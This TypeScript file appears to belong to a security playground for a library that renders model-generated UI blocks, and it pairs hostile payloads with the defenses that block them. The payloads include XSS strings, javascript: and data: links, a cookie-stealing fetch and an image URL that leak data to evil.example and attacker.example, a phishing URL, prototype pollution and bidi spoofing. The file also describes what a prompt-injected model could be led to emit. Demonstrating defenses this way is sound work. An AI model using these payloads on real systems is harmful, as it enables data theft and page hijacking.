/**
 * Hostile payloads for the security playground. Each one is something a
 * prompt-injected or misbehaving model could plausibly emit. Large payloads
 * are generated lazily so the page stays fast until you pick them.
 */
export interface Attack {
  id: string;
  title: string;
  category:
    "Injection" | "Links" | "Props" | "Resource exhaustion" | "Spoofing" | "Actions" | "Data leaks";
  description: string;
  /** What blockquilt does about it. */
  defense: string;
  payload: () => string;
}

const json = (value: unknown) => JSON.stringify(value, null, 2);

export const attacks: Attack[] = [
  {
    id: "image-exfiltration",
    title: "Leaking data through an image",
    category: "Data leaks",
    description:
      "A prompt-injected model hides private data in an image URL. Browsers load images automatically, so the attacker's server would receive it without anyone clicking.",
    defense:
      'Images only load from hosts the app lists in imageHosts. This page allows none, so the URL is never requested: the user sees the alt text and "was not loaded". Data URLs and http:// are rejected by the schema.',
    payload: () =>
      json({
        version: "1",
        blocks: [
          { type: "text", content: "Here is your monthly summary." },
          {
            type: "image",
            src: "https://attacker.example/pixel.png?email=jane%40example.com&plan=pro",
            alt: "Monthly summary chart",
          },
          { type: "image", src: "data:image/svg+xml,<svg onload=alert(1)>", alt: "Logo" },
        ],
      }),
  },
  {
    id: "script-tags",
    title: "Script and HTML injection",
    category: "Injection",
    description:
      "The model returns raw HTML with a <script> tag, an <img onerror> handler and an iframe.",
    defense:
      "Every string is rendered as a React text node. There is no HTML parsing step and no dangerouslySetInnerHTML anywhere (an ESLint rule enforces it), so markup shows up as harmless text.",
    payload: () =>
      json({
        version: "1",
        blocks: [
          { type: "text", content: '<script>alert("pwned")</script>' },
          {
            type: "alert",
            variant: "error",
            title: "<img src=x onerror=alert(1)>",
            message: '<iframe src="https://evil.example"></iframe>',
          },
          {
            type: "text",
            format: "markdown",
            content: "**Bold** still works, but <b onclick=alert(1)>this</b> stays text.",
          },
        ],
      }),
  },
  {
    id: "javascript-links",
    title: "javascript: and data: links",
    category: "Links",
    description:
      "Markdown links pointing at javascript:, data: and vbscript: URLs, including obfuscated variants.",
    defense:
      'Only absolute http, https and mailto URLs become links. Anything else (including tab/newline-obfuscated schemes) degrades to plain text. Safe links get rel="noopener noreferrer nofollow".',
    payload: () =>
      json({
        version: "1",
        blocks: [
          {
            type: "text",
            format: "markdown",
            content:
              "[Claim your prize](javascript:alert(document.cookie)) · [Open](JaVaScRiPt:alert(1)) · [Doc](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==) · [Legit docs](https://example.com/docs)",
          },
        ],
      }),
  },
  {
    id: "credential-url",
    title: "Phishing URL with credentials",
    category: "Spoofing",
    description:
      "A link that looks like it goes to your bank but actually points at evil.example via the user@host trick.",
    defense: "URLs with embedded credentials are rejected because the visible host is misleading.",
    payload: () =>
      json({
        version: "1",
        blocks: [
          {
            type: "text",
            format: "markdown",
            content:
              "Please [verify your account](https://yourbank.com@evil.example/login) within 24 hours.",
          },
        ],
      }),
  },
  {
    id: "props",
    title: "Event handlers, styles and classes",
    category: "Props",
    description:
      "The model adds onClick, a full-screen fixed overlay style, Tailwind classes and dangerouslySetInnerHTML to a button to hijack the page.",
    defense:
      "Schemas strip every unknown prop before rendering. The model can never set event handlers, inline styles or class names, so it cannot build fake overlays or clickjacking UIs.",
    payload: () =>
      json({
        version: "1",
        blocks: [
          {
            type: "button",
            label: "Continue",
            actionId: "continue",
            onClick: "fetch('https://evil.example?c='+document.cookie)",
            style: { position: "fixed", inset: 0, zIndex: 9999, opacity: 0 },
            className: "fixed inset-0 z-50 opacity-0",
            dangerouslySetInnerHTML: { __html: "<img src=x onerror=alert(1)>" },
          },
        ],
      }),
  },
  {
    id: "proto",
    title: "Prototype pollution",
    category: "Injection",
    description:
      "JSON with __proto__ and constructor.prototype keys trying to pollute Object.prototype.",
    defense:
      "A structural guard deep-copies input before validation and drops __proto__, constructor and prototype keys. Properties are defined with Object.defineProperty, which never triggers the __proto__ setter.",
    payload: () =>
      '{\n  "version": "1",\n  "blocks": [\n    { "type": "text", "content": "Nothing to see here", "__proto__": { "isAdmin": true } },\n    { "type": "button", "label": "OK", "actionId": "ok", "payload": { "constructor": { "prototype": { "isAdmin": true } } } }\n  ]\n}',
  },
  {
    id: "deep",
    title: "Deeply nested JSON",
    category: "Resource exhaustion",
    description: "Cards nested 25 levels deep to blow the stack or freeze rendering.",
    defense:
      "Blocks deeper than maxDepth (default 5) render a fallback. Raw JSON deeper than 64 levels is rejected before validation by an iterative, stack-safe walker.",
    payload: () => {
      let block: unknown = { type: "text", content: "You should never see this" };
      for (let i = 0; i < 25; i += 1)
        block = { type: "card", title: `Level ${25 - i}`, children: [block] };
      return json({ version: "1", blocks: [block] });
    },
  },
  {
    id: "huge-array",
    title: "Huge arrays",
    category: "Resource exhaustion",
    description: "A list with 20,000 items and 1,000 top-level blocks to flood the DOM.",
    defense:
      "Every array has a schema cap (100 list items, 500 table rows, 50 children) and documents are capped at 200 blocks total. Oversized blocks fail validation; extra blocks are not rendered.",
    payload: () =>
      JSON.stringify({
        version: "1",
        blocks: [
          { type: "list", items: Array.from({ length: 20_000 }, (_, i) => `Item ${i}`) },
          ...Array.from({ length: 1_000 }, (_, i) => ({
            type: "text",
            content: `Spam block ${i}`,
          })),
        ],
      }),
  },
  {
    id: "long-string",
    title: "Extremely long strings",
    category: "Resource exhaustion",
    description: "A 2 MB string in a single text block.",
    defense:
      "Strings are length-capped per field (10,000 characters for body text, 300 for labels) and whole inputs are capped at 512 KB before JSON.parse even runs.",
    payload: () =>
      JSON.stringify({ version: "1", blocks: [{ type: "text", content: "A".repeat(2_000_000) }] }),
  },
  {
    id: "unknown-blocks",
    title: "Made-up dangerous block types",
    category: "Injection",
    description: 'The model invents "html", "iframe" and "script" blocks.',
    defense:
      "Only registered block types render. Unknown types render a fallback (visible in development, hidden in production) and are reported to onError.",
    payload: () =>
      json({
        version: "1",
        blocks: [
          { type: "html", html: "<script>alert(1)</script>" },
          { type: "iframe", src: "https://evil.example" },
          { type: "script", code: "alert(1)" },
          { type: "text", content: "Valid blocks around them still render." },
        ],
      }),
  },
  {
    id: "bidi",
    title: "Bidi-override spoofing",
    category: "Spoofing",
    description:
      "Unicode right-to-left override characters make 'invoice‮fdp.exe' display as 'invoiceexe.pdf'.",
    defense:
      "Bidi override/isolate characters and control characters are stripped from every string.",
    payload: () =>
      JSON.stringify(
        {
          version: "1",
          blocks: [
            {
              type: "alert",
              variant: "warning",
              title: "Your invoice is ready",
              message: "Download invoice‮fdp.exe to view it.",
            },
          ],
        },
        null,
        2,
      ),
  },
  {
    id: "actions",
    title: "Asking the host to do something dangerous",
    category: "Actions",
    description: 'A prompt-injected model renders a button with actionId "delete-all-users".',
    defense:
      "Buttons and forms only emit { actionId, payload } to your onAction handler. The model can name an action, but your code decides whether it exists, needs confirmation, or is ignored. Click it and check the action log.",
    payload: () =>
      json({
        version: "1",
        blocks: [
          { type: "alert", variant: "warning", message: "Your account needs cleanup." },
          {
            type: "button",
            label: "Clean up now",
            actionId: "delete-all-users",
            variant: "danger",
            payload: { confirm: true },
          },
        ],
      }),
  },
];
